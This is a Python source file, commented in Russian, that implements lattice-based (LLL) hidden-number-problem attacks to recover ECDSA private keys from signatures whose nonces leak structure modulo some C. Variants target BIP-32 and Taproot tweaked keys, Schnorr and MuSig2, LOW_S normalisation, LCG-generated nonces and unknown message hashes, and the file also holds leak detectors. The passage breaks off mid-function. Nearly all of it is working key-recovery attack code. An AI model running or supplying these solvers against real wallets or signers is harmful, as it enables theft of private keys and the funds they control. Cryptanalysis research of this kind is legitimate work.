#!/usr/bin/env python3
"""
ecdsa_c_diff_solver.py — Разностный C-редукционный LLL-решатель ECDSA HNP
(реализация подтверждённых гипотез H4 и обобщённой H1).

Позволяет восстанавливать приватный ключ d по группе ECDSA-подписей (r, s, z),
у которых 256-битные одноразовые ключи k_i имеют общий (даже неизвестный!) остаток
по модулю C (или малую разность |(k_i - k_0) mod C|), за счёт сокращения сдвига B_r
в разностях и последующего умножения на C^-1 mod N.
"""

from __future__ import annotations

import argparse
import csv
import math
import os
import re
import secrets
import subprocess
import sys
import tempfile
import time
from pathlib import Path
from typing import Callable, List, Optional, Sequence, Tuple

from core import CURVE_PROFILES, KNOWN_MODULES, G, N, ec_mul, lll_reduce, parse_pubkey_hex


Signature = Tuple[int, int, int]  # (r, s, z)


def load_csv_signatures(path: Path, limit: Optional[int] = None) -> List[Signature]:
    """Читает подписи <r_hex>,<s_hex>,<z_hex> из CSV-файла репозитория."""
    sigs: List[Signature] = []
    with path.open("r", encoding="utf-8", errors="ignore") as f:
        reader = csv.reader(f)
        for row in reader:
            if not row or len(row) < 3:
                continue
            r_s, s_s, z_s = row[0].strip(), row[1].strip(), row[2].strip()
            if not r_s or r_s.startswith("#") or r_s.lower() == "r":
                continue
            try:
                r = int(r_s, 16) % N
                s = int(s_s, 16) % N
                z = int(z_s, 16) % N
            except ValueError:
                continue
            if r != 0 and s != 0:
                sigs.append((r, s, z))
                if limit is not None and len(sigs) >= limit:
                    break
    return sigs


def infer_pubkey_from_filename(path: Path) -> Optional[Tuple[int, int]]:
    m = re.search(r"pub_([0-9a-fA-F]{66}|[0-9a-fA-F]{130})", path.name)
    if not m:
        return None
    try:
        return parse_pubkey_hex(m.group(1))
    except ValueError:
        return None


def verify_private_key(d_cand: int, sigs: Sequence[Signature], pubkey: Optional[Tuple[int, int]] = None) -> bool:
    """Проверяет кандидата d по публичному ключу Q или по контрольным подписям (r, s, z)."""
    d_cand %= N
    if d_cand == 0:
        return False
    if pubkey is not None:
        return ec_mul(d_cand, G) == pubkey
    # Проверка по первой подписи: R_x mod N == r0
    r0, s0, z0 = sigs[0]
    k0 = ((z0 + r0 * d_cand) * pow(s0, -1, N)) % N
    if k0 == 0:
        return False
    pt = ec_mul(k0, G)
    if pt is None or (pt[0] % N) != r0:
        return False
    if len(sigs) > 1:
        r1, s1, z1 = sigs[1]
        k1 = ((z1 + r1 * d_cand) * pow(s1, -1, N)) % N
        pt1 = ec_mul(k1, G)
        return pt1 is not None and (pt1[0] % N) == r1
    return True


def _centered(x: int, mod: int) -> int:
    """Возвращает представителя x mod mod в интервале [-mod//2, mod//2]."""
    x %= mod
    return x - mod if x > mod // 2 else x


def _solve_ab_hnp(
    sigs: Sequence[Signature],
    A: Sequence[int],
    B_vec: Sequence[int],
    scale_S: int,
    pubkey: Optional[Tuple[int, int]] = None,
    verify_fn: Optional[Callable[[int], bool]] = None,
) -> Optional[int]:
    """Общий LLL-решатель линейных сравнений q_i ≡ A_i * d + B_i (mod N) при |q_i * scale_S| <= N."""
    dim = len(A)
    if dim < 2:
        return None
    M = [[0] * (dim + 2) for _ in range(dim + 2)]
    for i in range(dim):
        M[i][i] = N * scale_S
        M[dim][i] = A[i] * scale_S
        M[dim + 1][i] = B_vec[i] * scale_S
    M[dim][dim] = 1
    M[dim + 1][dim + 1] = N

    red = lll_reduce(M)
    checker = verify_fn if verify_fn is not None else (lambda d_try: verify_private_key(d_try, sigs, pubkey=pubkey))
    for row in red:
        cand = abs(row[dim]) % N
        for d_try in (cand, (N - cand) % N):
            if checker(d_try):
                return d_try
    return None


def solve_diff_c_hnp(
    sigs: Sequence[Signature],
    C: int,
    pubkey: Optional[Tuple[int, int]] = None,
    delta_bound: Optional[int] = None,
    verify_fn: Optional[Callable[[int], bool]] = None,
) -> Optional[int]:
    """
    Решает задачу восстановления d по группе подписей с общим неизвестным (k_i mod C):
      k_i = t_i * d + u_i (mod N), где t_i = r_i * s_i^-1, u_i = z_i * s_i^-1.
      (k_i - k_0) * C^-1 ≡ A_i * d + B_i (mod N), и |(k_i - k_0)/C| < delta_bound (по умолч. N // C).
    """
    if len(sigs) < 3:
        return None
    if math.gcd(C, N) != 1:
        raise ValueError(f"C={C} не взаимно прост с N")

    invC = pow(C, -1, N)
    ts = []
    us = []
    for r, s, z in sigs:
        s_inv = pow(s, -1, N)
        ts.append((r * s_inv) % N)
        us.append((z * s_inv) % N)

    A = [((ts[i] - ts[0]) * invC) % N for i in range(1, len(sigs))]
    B_vec = [((us[i] - us[0]) * invC) % N for i in range(1, len(sigs))]
    S = C if delta_bound is None else max(1, N // delta_bound)
    return _solve_ab_hnp(sigs, A, B_vec, S, pubkey=pubkey, verify_fn=verify_fn)


def solve_direct_c_hnp(
    sigs: Sequence[Signature],
    C: int,
    known_rem: int = 0,
    pubkey: Optional[Tuple[int, int]] = None,
    verify_fn: Optional[Callable[[int], bool]] = None,
) -> Optional[int]:
    """
    Прямой (безразностный) C-решатель при известном k_i ≡ known_rem (mod C) (по умолч. 0, т.е. C | k_i).
    Центрирование q'_i = q_i - floor(N / (2*C)) дает |q'_i| <= N / (2*C) и экономит 1 подпись и 1 бит на подпись.
    """
    if len(sigs) < 2:
        return None
    if math.gcd(C, N) != 1:
        raise ValueError(f"C={C} не взаимно прост с N")

    invC = pow(C, -1, N)
    rem_mod = known_rem % C
    half_q = (N // C) // 2
    A: List[int] = []
    B_vec: List[int] = []
    for r, s, z in sigs:
        s_inv = pow(s, -1, N)
        t_i = (r * s_inv) % N
        u_i = (z * s_inv) % N
        A.append((t_i * invC) % N)
        B_vec.append((((u_i - rem_mod) * invC) - half_q) % N)

    return _solve_ab_hnp(sigs, A, B_vec, 2 * C, pubkey=pubkey, verify_fn=verify_fn)


def blind_detect_c_leak(
    sigs: Sequence[Signature],
    C: int,
    known_rem: int = 0,
    threshold_bits: float = 258.0,
    pubkey: Optional[Tuple[int, int]] = None,
) -> Tuple[bool, float, Optional[int]]:
    """
    Слепой детектор утечки k_i ≡ known_rem (mod C) БЕЗ знания приватного ключа d (гипотеза H149).

    Строит центрированную LLL-решётку и измеряет минимальную битовую норму среди строк
    с ненулевой последней координатой (rw[m + 1] != 0), исключающей однородные решения.
    Возвращает (detected, min_norm_bits, recovered_d_or_None).
    """
    m = len(sigs)
    if m < 2 or math.gcd(C, N) != 1:
        return False, 999.0, None
    invC = pow(C, -1, N)
    rem_mod = known_rem % C
    half_q = (N // C) // 2
    M = [[0] * (m + 2) for _ in range(m + 2)]
    for i, (r, s, z) in enumerate(sigs):
        si = pow(s, -1, N)
        t_i = (r * si) % N
        u_i = (z * si) % N
        M[i][i] = N * C
        M[m][i] = ((t_i * invC) % N) * C
        M[m + 1][i] = _centered(((u_i - rem_mod) * invC) % N - half_q, N) * C
    M[m][m] = 1
    M[m + 1][m + 1] = N

    red = lll_reduce(M)
    target_rows = [rw for rw in red if rw[m + 1] != 0]
    if not target_rows:
        return False, 999.0, None

    min_norm_sq = min(sum(x * x for x in rw) for rw in target_rows)
    min_bits = 0.5 * math.log2(min_norm_sq) if min_norm_sq > 0 else 0.0

    d_found: Optional[int] = None
    for rw in target_rows:
        cand = abs(rw[m]) % N
        for d_try in (cand, (N - cand) % N):
            if verify_private_key(d_try, sigs, pubkey=pubkey):
                d_found = d_try
                break
        if d_found is not None:
            break

    detected = (d_found is not None) or (min_bits < threshold_bits)
    return detected, min_bits, d_found


def blind_detect_diff_c_leak(
    sigs: Sequence[Signature],
    C: int,
    threshold_bits: float = 259.5,
    pubkey: Optional[Tuple[int, int]] = None,
    groups: Optional[Sequence[Tuple[Sequence[Signature], int]]] = None,
) -> Tuple[bool, float, Optional[int]]:
    """
    Слепой разностный LLL-детектор утечки k_i ≡ r_common (mod C) с НЕИЗВЕСТНЫМ r_common != 0
    (гипотезы H149 + H4, а при передаче groups — мультигрупповой H149 + H80).
    Возвращает (detected, min_norm_bits, recovered_d_or_None).
    """
    active_groups: Sequence[Tuple[Sequence[Signature], int]] = groups if groups is not None else [(sigs, C)]
    diffs: List[Tuple[int, int, int]] = []
    all_sigs: List[Signature] = []
    for g_sigs, Cm in active_groups:
        if len(g_sigs) < 2 or Cm <= 1 or math.gcd(Cm, N) != 1:
            continue
        all_sigs.extend(g_sigs)
        invC = pow(Cm, -1, N)
        s0i = pow(g_sigs[0][1], -1, N)
        t0 = (g_sigs[0][0] * s0i) % N
        u0 = (g_sigs[0][2] * s0i) % N
        for r, s, z in g_sigs[1:]:
            si = pow(s, -1, N)
            ti = (r * si) % N
            ui = (z * si) % N
            diffs.append((((ti - t0) * invC) % N, ((ui - u0) * invC) % N, Cm))

    dim = len(diffs)
    if dim < 2:
        return False, 999.0, None
    M = [[0] * (dim + 2) for _ in range(dim + 2)]
    for i, (A_i, B_i, Cm) in enumerate(diffs):
        M[i][i] = N * Cm
        M[dim][i] = A_i * Cm
        M[dim + 1][i] = _centered(B_i, N) * Cm
    M[dim][dim] = 1
    M[dim + 1][dim + 1] = N

    red = lll_reduce(M)
    target_rows = [rw for rw in red if rw[dim + 1] != 0]
    if not target_rows:
        return False, 999.0, None
    min_norm_sq = min(sum(x * x for x in rw) for rw in target_rows)
    min_bits = 0.5 * math.log2(min_norm_sq) if min_norm_sq > 0 else 0.0

    d_found: Optional[int] = None
    for rw in target_rows:
        cand = abs(rw[dim]) % N
        for d_try in (cand, (N - cand) % N):
            if verify_private_key(d_try, all_sigs, pubkey=pubkey):
                d_found = d_try
                break
        if d_found is not None:
            break
    detected = (d_found is not None) or (min_bits < threshold_bits)
    return detected, min_bits, d_found


def solve_diff_lows_c_hnp(
    sigs: Sequence[Signature],
    C: int,
    pubkey: Optional[Tuple[int, int]] = None,
    verify_fn: Optional[Callable[[int], bool]] = None,
    max_sigs_mask: int = 8,
) -> Optional[int]:
    """
    Разностный C-HNP при активной нормализации BIP-62 LOW_S (гипотезы H4 + H141 + H9):
    когда k_i_orig ≡ r_common (mod C) с неизвестным r_common != 0, нормализация s_i -> N - s_i
    превращает часть остатков в антиподальный (N - r_common) mod C.
    Фиксирует знак 0-й подписи и перебирает знаки s_i -> (s_i или N - s_i) на минимальном окне.
    """
    if len(sigs) < 3 or C <= 1 or math.gcd(C, N) != 1:
        return None
    c_bits = max(1, C.bit_length() - 1)
    min_needed = max(3, (260 + c_bits - 1) // c_bits + 1)
    m_use = min(len(sigs), max(min_needed, 3), max_sigs_mask)
    batch = list(sigs[:m_use])

    checker = verify_fn if verify_fn is not None else (lambda d_try: verify_private_key(d_try, sigs, pubkey=pubkey))
    for mask in range(1 << (m_use - 1)):
        flipped: List[Signature] = [batch[0]]
        for i in range(1, m_use):
            r, s, z = batch[i]
            if (mask >> (i - 1)) & 1:
                s = (N - s) % N
            flipped.append((r, s, z))
        res = solve_diff_c_hnp(flipped, C, pubkey=pubkey, verify_fn=checker)
        if res is not None:
            return res
    return None


def solve_split_group_c_hnp(
    groups: Sequence[Tuple[Sequence[Signature], int]],
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[int]:
    """
    Двух-/мультигрупповой diff-LLL (гипотеза H80): объединяет подписи от нескольких
    разных неизвестных остатков (группа g имеет свой неизвестный остаток r_g mod C_g)
    в общую LLL-решётку для восстановления единого d.
    """
    diffs: List[Tuple[int, int, int]] = []
    all_sigs: List[Signature] = []
    for sigs, Cm in groups:
        if len(sigs) < 2:
            continue
        if math.gcd(Cm, N) != 1:
            raise ValueError(f"C={Cm} не взаимно прост с N")
        all_sigs.extend(sigs)
        invC = pow(Cm, -1, N)
        s0i = pow(sigs[0][1], -1, N)
        t0 = (sigs[0][0] * s0i) % N
        u0 = (sigs[0][2] * s0i) % N
        for r, s, z in sigs[1:]:
            si = pow(s, -1, N)
            ti = (r * si) % N
            ui = (z * si) % N
            diffs.append((((ti - t0) * invC) % N, ((ui - u0) * invC) % N, Cm))

    dim = len(diffs)
    if dim < 2:
        return None
    M = [[0] * (dim + 2) for _ in range(dim + 2)]
    for i, (A_i, B_i, Cm) in enumerate(diffs):
        M[i][i] = N * Cm
        M[dim][i] = A_i * Cm
        M[dim + 1][i] = _centered(B_i, N) * Cm
    M[dim][dim] = 1
    M[dim + 1][dim + 1] = N
    red = lll_reduce(M)
    for row in red:
        cand = abs(row[dim]) % N
        for d_try in (cand, (N - cand) % N):
            if verify_private_key(d_try, all_sigs, pubkey=pubkey):
                return d_try
    return None


def solve_partial_msb_c_hnp(
    sigs_with_msb: Sequence[Tuple[int, int, int, int]],
    C: int,
    msb_bits: int,
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[int]:
    """
    Гибридный решатель MSB + C|k (гипотеза H138): принимает [(r, s, z, hi_msb), ...],
    где hi_msb = k_i >> (256 - msb_bits), и C | k_i.
    """
    m = len(sigs_with_msb)
    if m < 2 or not (1 <= msb_bits < 256) or math.gcd(C, N) != 1:
        return None
    shift = 1 << (256 - msb_bits)
    invC = pow(C, -1, N)
    max_q = (shift // C) + 1
    half_q = max_q // 2
    scale = max(1, (1 << 256) // max_q)
    raw_sigs: List[Signature] = [(r, s, z) for r, s, z, _ in sigs_with_msb]

    M = [[0] * (m + 2) for _ in range(m + 2)]
    for i, (r, s, z, hi) in enumerate(sigs_with_msb):
        rem_hi = (hi * shift) % C
        known_offset = hi * shift - rem_hi
        z_adj = (z - s * known_offset) % N
        si = pow(s, -1, N)
        M[i][i] = N * scale
        M[m][i] = ((r * si * invC) % N) * scale
        M[m + 1][i] = _centered(((z_adj * si * invC) % N) - half_q, N) * scale
    M[m][m] = 1
    M[m + 1][m + 1] = 1 << 256

    red = lll_reduce(M)
    for row in red:
        cand = abs(row[m]) % N
        for d_try in (cand, (N - cand) % N):
            if verify_private_key(d_try, raw_sigs, pubkey=pubkey):
                return d_try
    return None


def solve_bip32_tweaks_c_hnp(
    sigs_with_tweaks: Sequence[Tuple[int, int, int, int]],
    C: int,
    known_rem: Optional[int] = 0,
    master_pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[int]:
    """
    BIP-32 Non-Hardened / Taproot (BIP-341) атака (гипотезы H102, H134):
    подписи сделаны РАЗНЫМИ дочерними ключами d_i = (d_master + tweak_i) mod N
    с публичными tweak_i. Восстанавливает единый мастер-ключ d_master.
    """
    eff_sigs: List[Signature] = [
        (r, s, (z + r * tweak) % N) for r, s, z, tweak in sigs_with_tweaks
    ]
    def _verify(d_cand: int) -> bool:
        if master_pubkey is not None and ec_mul(d_cand, G) != master_pubkey:
            return False
        for r, s, z, tweak in sigs_with_tweaks[:2]:
            k = ((z + r * ((d_cand + tweak) % N)) * pow(s, -1, N)) % N
            if k == 0:
                return False
            pt = ec_mul(k, G)
            if pt is None or (pt[0] % N) != r:
                return False
        return True

    if known_rem is None:
        return solve_diff_c_hnp(eff_sigs, C, verify_fn=_verify)
    return solve_direct_c_hnp(eff_sigs, C, known_rem=known_rem, verify_fn=_verify)


def solve_multiplicative_rotation_c_hnp(
    sigs_with_mult: Sequence[Tuple[int, int, int, int]],
    C: int,
    known_rem: Optional[int] = 0,
    master_pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[int]:
    """
    Мультипликативная ротация ключей d_i = (u_i * d_master) mod N (гипотеза H155):
    восстанавливает d_master по набору (r_i, s_i, z_i, u_i) с утечкой mod C.
    """
    eff_sigs: List[Signature] = [
        ((r * u) % N, s, z) for r, s, z, u in sigs_with_mult
    ]
    def _verify(d_cand: int) -> bool:
        if master_pubkey is not None and ec_mul(d_cand, G) != master_pubkey:
            return False
        for r, s, z, u in sigs_with_mult[:2]:
            d_i = (u * d_cand) % N
            k = ((z + r * d_i) * pow(s, -1, N)) % N
            if k == 0:
                return False
            pt = ec_mul(k, G)
            if pt is None or (pt[0] % N) != r:
                return False
        return True

    if known_rem is None:
        return solve_diff_c_hnp(eff_sigs, C, verify_fn=_verify)
    return solve_direct_c_hnp(eff_sigs, C, known_rem=known_rem, verify_fn=_verify)


def solve_linear_schnorr_c_hnp(
    schnorr_sigs: Sequence[Tuple[int, int]],
    C: int,
    known_rem: Optional[int] = 0,
    pubkey: Optional[Tuple[int, int]] = None,
    r_points_x: Optional[Sequence[int]] = None,
) -> Optional[int]:
    """
    Линейный Schnorr / MuSig2-решатель s_i ≡ k_i + e_i * d (mod N) без s_i^-1 (гипотезы H132, H136).
    Для MuSig2 подавайте (e_i * a_A % N, s_A_i).
    """
    eff_sigs: List[Signature] = [((-e) % N, 1, s) for e, s in schnorr_sigs]
    def _verify(d_cand: int) -> bool:
        if d_cand == 0:
            return False
        if pubkey is not None:
            return ec_mul(d_cand, G) == pubkey
        if r_points_x is not None:
            for (e, s), rx in zip(schnorr_sigs[:2], r_points_x[:2]):
                k = (s - e * d_cand) % N
                pt = ec_mul(k, G)
                if pt is None or (pt[0] % N) != rx:
                    return False
            return True
        rems = [((s - e * d_cand) % N) % C for e, s in schnorr_sigs]
        if known_rem is not None:
            return all(rm == (known_rem % C) for rm in rems)
        return len(set(rems)) == 1

    if known_rem is None:
        return solve_diff_c_hnp(eff_sigs, C, verify_fn=_verify)
    return solve_direct_c_hnp(eff_sigs, C, known_rem=known_rem, verify_fn=_verify)


def solve_lcg_drift_c_hnp(
    sigs: Sequence[Signature],
    a_lcg: int,
    C: int,
    jitter_bits: int = 100,
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[int]:
    """
    LCG с известным множителем + неизвестный джиттер k_i = a_lcg * k_{i-1} + delta_i mod N,
    где C | k_0 и |delta_i| < 2^jitter_bits (гипотезы H59, H75). Достаточно 3 подписей.
    """
    m = len(sigs)
    if m < 3 or math.gcd(C, N) != 1:
        return None
    J_b = 1 << jitter_bits
    W_eq = N
    W_q = C
    W_j = max(1, N // J_b)
    dim = 2 * m + 2
    M = [[0] * dim for _ in range(dim)]
    for i in range(m):
        M[i][i] = N * W_eq
    for i in range(m):
        M[m][i] = ((-pow(a_lcg, i, N) * C) % N) * W_eq
    M[m][m] = W_q
    for j in range(1, m):
        for i in range(j, m):
            M[m + j][i] = ((-pow(a_lcg, i - j, N)) % N) * W_eq
        M[m + j][m + j] = W_j
    for i, (r, s, z) in enumerate(sigs):
        si = pow(s, -1, N)
        M[2 * m][i] = ((r * si) % N) * W_eq
        M[2 * m + 1][i] = ((z * si) % N) * W_eq
    M[2 * m][2 * m] = 1
    M[2 * m + 1][2 * m + 1] = N

    red = lll_reduce(M)
    for row in red:
        cand = abs(row[2 * m]) % N
        for d_try in (cand, (N - cand) % N):
            if verify_private_key(d_try, sigs, pubkey=pubkey):
                return d_try
    return None


def solve_unknown_hash_c_hnp(
    rs_pairs: Sequence[Tuple[int, int]],
    C: int,
    z_bits: int = 64,
    pubkey: Optional[Tuple[int, int]] = None,
    tweaks: Optional[Sequence[int]] = None,
    signed_low_s: bool = False,
) -> Optional[Tuple[int, List[int]]]:
    """
    Unknown-Hash ECDSA + гибрид LOW_S и BIP-32/Taproot (гипотезы H110 + H141 + H134):
    атакующий видит ТОЛЬКО пары (r_i, s_i) без хешей z_i (0 <= z_i < 2^z_bits, C | k_i).
    Поддерживает публичные tweaks (d_i = d_master + tweak_i) и нормализацию BIP-62 LOW_S
    (центрирование q_i около 0 без перебора 2^m знаков).
    """
    m = len(rs_pairs)
    if m < 3 or math.gcd(C, N) != 1:
        return None
    if tweaks is not None and len(tweaks) != m:
        raise ValueError("Длина tweaks должна совпадать с числом подписей")
    tw_list = list(tweaks) if tweaks is not None else [0] * m

    Z_b = 1 << z_bits
    q_b = N // C
    q_center = 0 if signed_low_s else (q_b // 2)
    W_z = max(1, N // Z_b)
    W_q = C
    dim = 2 * m + 2
    M = [[0] * dim for _ in range(dim)]
    for i, ((r_i, s_i), tw_i) in enumerate(zip(rs_pairs, tw_list)):
        M[i][i] = N * W_z
        M[m + i][i] = ((s_i * C) % N) * W_z
        M[m + i][m + i] = W_q
        M[2 * m][i] = (-r_i) * W_z
        shift_z = (-r_i * tw_i - (Z_b // 2)) % N
        M[2 * m + 1][i] = _centered(shift_z, N) * W_z
        M[2 * m + 1][m + i] = (-q_center) * W_q
    M[2 * m][2 * m] = 1
    M[2 * m + 1][2 * m + 1] = N

    red = lll_reduce(M)
    for rw in red:
        if abs(rw[2 * m + 1]) != N:
            continue
        sgn = 1 if rw[2 * m + 1] == N else -1
        d_cand = (sgn * rw[2 * m]) % N
        if d_cand == 0:
            continue
        if pubkey is not None and ec_mul(d_cand, G) != pubkey:
            continue
        z_rec = [(sgn * rw[i] // W_z) + (Z_b // 2) for i in range(m)]
        ok = True
        for (r_i, s_i), tw_i, z_i in zip(rs_pairs, tw_list, z_rec):
            if not (0 <= z_i < Z_b):
                ok = False
                break
            d_eff = (d_cand + tw_i) % N
            k_i = ((z_i + r_i * d_eff) * pow(s_i, -1, N)) % N
            if k_i == 0:
                ok = False
                break
            pt = ec_mul(k_i, G)
            if pt is None or (pt[0] % N) != r_i:
                ok = False
                break
        if ok:
            return d_cand, z_rec
    return None


def solve_repeated_128b_half_extended(
    sigs: Sequence[Signature],
    C: int,
    noise_bits: int = 0,
    lsb_bits: int = 0,
    known_lo_rems: Optional[Sequence[int]] = None,
    jitter: bool = False,
    signed_low_s: bool = False,
    pubkey: Optional[Tuple[int, int]] = None,
) -> Optional[int]:
    """
    Комбинированный решатель повтора 128b-половины nonce (гипотезы H103 + H41 + H135 + H48 + H141):
      k_i = w_i * (1 + 2^128) + eps_i, где C | w_i (и опционально 2^lsb_bits | w_i по H48).
      - noise_bits > 0 (H41): |eps_i| < 2^noise_bits (достаточно 3 подписей при ~20-32b шума!);
      - jitter=True (H135): eps_i in {-1, 0, +1} (2 подписи, <= 4 вызова LLL).
    """
    m = len(sigs)
    if m < 2 or C <= 1 or math.gcd(C, N) != 1:
        return None
    D_w = C
    rems_w = [0] * m
    if lsb_bits > 0:
        mod2 = 1 << lsb_bits
        if known_lo_rems is not None and len(known_lo_rems) == m:
            D_w, _ = crt_merge_congruences([(C, 0), (mod2, 0)])
            rems_w = [crt_merge_congruences([(C, 0), (mod2, lo % mod2)])[1] for lo in known_lo_rems]
        else:
            D_w, _ = crt_merge_congruences([(C, 0), (mod2, 0)])

    M128 = 1 + (1 << 128)
    C_eff = (D_w * M128) % N
    if math.gcd(C_eff, N) != 1:
        return None

    if noise_bits > 0:
        known_eff = [(rw * M128) % C_eff for rw in rems_w]
        # Поскольку q_w < 2^128 // D_w (<< N // C_eff), центрируем q в H41 с учётом точной границы q_bound!
        q_bound = max(2, (1 << 128) // D_w)
        E_b = 1 << noise_bits
        W_e = max(1, N // E_b)
        W_q = max(1, N // q_bound)
        dim = 2 * m + 2
        M = [[0] * dim for _ in range(dim)]
        for i in range(m):
            M[i][i] = N * W_e
            M[m + i][i] = (-C_eff) * W_e
            M[m + i][m + i] = W_q
        eps_center = 0 if signed_low_s else (E_b // 2)
        q_center = 0 if signed_low_s else (q_bound // 2)
        for i, (r, s, z) in enumerate(sigs):
            rk = (known_eff[i] % C_eff)
            si = pow(s, -1, N)
            M[2 * m][i] = ((r * si) % N) * W_e
            M[2 * m + 1][i] = _centered(((z * si) % N) - rk - eps_center, N) * W_e
            M[2 * m + 1][m + i] = -q_center * W_q
        M[2 * m][2 * m] = 1
        M[2 * m + 1][2 * m + 1] = N
        red = lll_reduce(M)
        for rw in red:
            cand = abs(rw[2 * m]) % N
            for d_try in (cand, (N - cand) % N):
                if verify_private_key(d_try, sigs, pubkey=pubkey):
                    return d_try
        return None

    # Без большого шума: ±1 джиттер на первых 2 подписях (или 0 для прямого случая)
    inv_eff = pow(C_eff, -1, N)
    q_bound = max(2, (1 << 128) // D_w)
    W = max(1, N // q_bound)
    q_center = 0 if signed_low_s else (q_bound // 2)
    jitter_choices = (0, 1, -1) if jitter else (0,)
    combos: List[Tuple[int, ...]]
    if not jitter:
        combos = [(0,) * m]
    elif m <= 3:
        from itertools import product
        combos = sorted(product(jitter_choices, repeat=m), key=lambda t: sum(abs(x) for x in t))
    else:
        from itertools import product
        combos = [t + (0,) * (m - 3) for t in sorted(product((0, 1, -1), repeat=3), key=lambda t: sum(abs(x) for x in t))]
    for j_vec in combos:
        M = [[0] * (m + 2) for _ in range(m + 2)]
        for i, (r, s, z) in enumerate(sigs):
            eps_i = j_vec[i] if i < len(j_vec) else 0
            offset_k = (rems_w[i] * M128 + eps_i) % N
            si = pow(s, -1, N)
            M[i][i] = N * W
            M[m][i] = ((r * si * inv_eff) % N) * W
            M[m + 1][i] = _centered((((z * si - offset_k) * inv_eff) % N) - q_center, N) * W
        M[m][m] = 1
        M[m + 1][m + 1] = N
        red = lll_reduce(M)
        for rw in red:
            cand = abs(rw[m]) % N
            for d_try in (cand, (N - cand) % N):
                if verify_private_key(d_try, sigs, pubkey=pubkey):
                    return d_try
    return None


def crt_merge_congruences(congruences: Sequence[Tuple[int, int]]) -> Tuple[int, int]:
    """Объединяет систему сравнений x ≡ r_i (mod M_i) в (M_total, r_total) с учётом произвольных gcd."""
    M_tot = 1
    r_tot = 0
    for M_i, r_i in congruences:
        if M_i <= 1:
            continue
        r_i %= M_i
        g = math.gcd(M_tot, M_i)
        if (r_i - r_tot) % g != 0:
            raise ValueError(f"Несовместная система сравнений: ({M_tot}, {r_tot}) и ({M_i}, {r_i})")
        m1 = M_tot // g
        m2 = M_i // g
        t = (((r_i - r_tot) // g) * pow(m1, -1, m2)) % m2
        lcm_val = m1 * M_i
        r_tot = (r_tot + M_tot * t) % lcm_val
        M_tot = lcm_val
    return M_tot, r_tot


def solve_heterogeneous_c_hnp(
    entries: Sequence[Tuple[Signature, int, int]],
    pubkey: Optional[Tuple[int, int]] = None,
    verify_fn: Optional[Callable[[int], bool]] = None,
) -> Optional[int]:
    """
    Общий неоднородный C-HNP решатель (гипотезы H10, H44, H77):
    каждая запись задаётся как ((r_i, s_i, z_i), C_i, rem_i), где k_i ≡ rem_i (mod C_i).
    """
    m = len(entries)
    if m < 2:
        return None
    sigs = [e[0] for e in entries]
    M = [[0] * (m + 2) for _ in range(m + 2)]
    for i, ((r, s, z), C_i, rem_i) in enumerate(entries):
        if C_i <= 1 or math.gcd(C_i, N) != 1:
            return None
        invC = pow(C_i, -1, N)
        half_q = (N // C_i) // 2
        si = pow(s, -1, N)
        M[i][i] = N * C_i
        M[m][i] = ((r * si * invC) % N) * C_i
        M[m + 1][i] = _centered((((z * si - (rem_i % C_i)) * invC) % N) - half_q, N) * C_i
    M[m][m] = 1
    M[m + 1][m + 1] = N

    red = lll_reduce(M)
    checker = verify_fn if verify_fn is not None else (lambda d_try: verify_private_key(d_try, sigs, pubkey=pubkey))
    for rw in red:
        cand = abs(rw[m]) % N
        for d_try in (cand, (N - cand) % N):
            if checker(d_try):
                return d_try
    return None


def solve_near_c_divisor_hnp(
    sigs: Sequence[Signature],
    D: int,
    noise_bits: int = 20,
    known_rems: Optional[Sequence[int]] = None,
    signed_low_s: bool = False,
    pubkey: Optional[Tuple[int, int]] = None,
    verify_fn: Optional[Callable[[int], bool]] = None,
) -> Optional[int]:
    """
    Near-C-Divisor решатель (гипотезы H41, H72 и гибрид с BIP-62 LOW_S H141):
      k_i = q_i * D + r_i + eps_i (mod N), где |eps_i| < 2^noise_bits.
    При signed_low_s=True и r_i=0 центрирует шум около 0 (-E..+E) и q_i около 0,
    что делает атаку инвариантной к нормализации s <= N/2 без перебора 2^m знаков!
    """
    m = len(sigs)
    if m < 3 or D <= 1 or math.gcd(D, N) != 1 or not (1 <= noise_bits < 250):
        return None
    if known_rems is not None and len(known_rems) != m:
        raise ValueError("Длина known_rems должна совпадать с числом подписей")

    E_b = 1 << noise_bits
    q_b = N // D
    W_e = max(1, N // E_b)
    W_q = D
    dim = 2 * m + 2
    M = [[0] * dim for _ in range(dim)]
    for i in range(m):
        M[i][i] = N * W_e
        M[m + i][i] = (-D) * W_e
        M[m + i][m + i] = W_q

    eps_center = 0 if signed_low_s else (E_b // 2)
    q_center = 0 if signed_low_s else (q_b // 2)
    for i, (r, s, z) in enumerate(sigs):
        rk = (known_rems[i] % D) if known_rems is not None else 0
        si = pow(s, -1, N)
        t_i = (r * si) % N
        u_i = (z * si) % N
        M[2 * m][i] = t_i * W_e
        M[2 * m + 1][i] = _centered(u_i - rk - eps_center, N) * W_e
        M[2 * m + 1][m + i] = -q_center * W_q
    M[2 * m][2 * m] = 1
    M[2 * m + 1][2 * m + 1] = N

    red = lll_reduce(M)
    checker = verify_fn if verify_fn is not None else (lambda d_try: verify_private_key(d_try, sigs, pubkey=pubkey))
    for rw in red:
        cand = abs(rw[2 * m]) % N
        for d_try in (cand, (N - cand) % N):
            if checker(d_try):
                return d_try
    return None


def solve_diff_divisible_pairs_c_hnp(
    pairs: Sequence[Tuple[Signature, Signature]],
    D: int,
    pubkey: Optional[Tuple[int, int]] = None,
    verify_fn: Optional[Callable[[int], bool]] = None,
) -> Optional[int]:
    """
    Атака по разностно-делимым независимым парам (гипотеза H45):
    в каждой паре (sig_a, sig_b) выполняется D | (k_b - k_a), тогда как сами k_a, k_b
    случайны и их остатки mod D у разных пар никак не связаны.
    """
    if len(pairs) < 2 or D <= 1 or math.gcd(D, N) != 1:
        return None
    invD = pow(D, -1, N)
    A: List[int] = []
    B_vec: List[int] = []
    flat_sigs: List[Signature] = []
    for sig_a, sig_b in pairs:
        r1, s1, z1 = sig_a
        r2, s2, z2 = sig_b
        s1i, s2i = pow(s1, -1, N), pow(s2, -1, N)
        A.append(((r2 * s2i - r1 * s1i) * invD) % N)
        B_vec.append(((z2 * s2i - z1 * s1i) * invD) % N)
        flat_sigs.append(sig_a)
        flat_sigs.append(sig_b)
    return _solve_ab_hnp(flat_sigs, A, B_vec, D, pubkey=pubkey, verify_fn=verify_fn)


def solve_multi_congruence_c_hnp(
    sigs: Sequence[Signature],
    shifts_and_mods: Sequence[Tuple[int, int]],
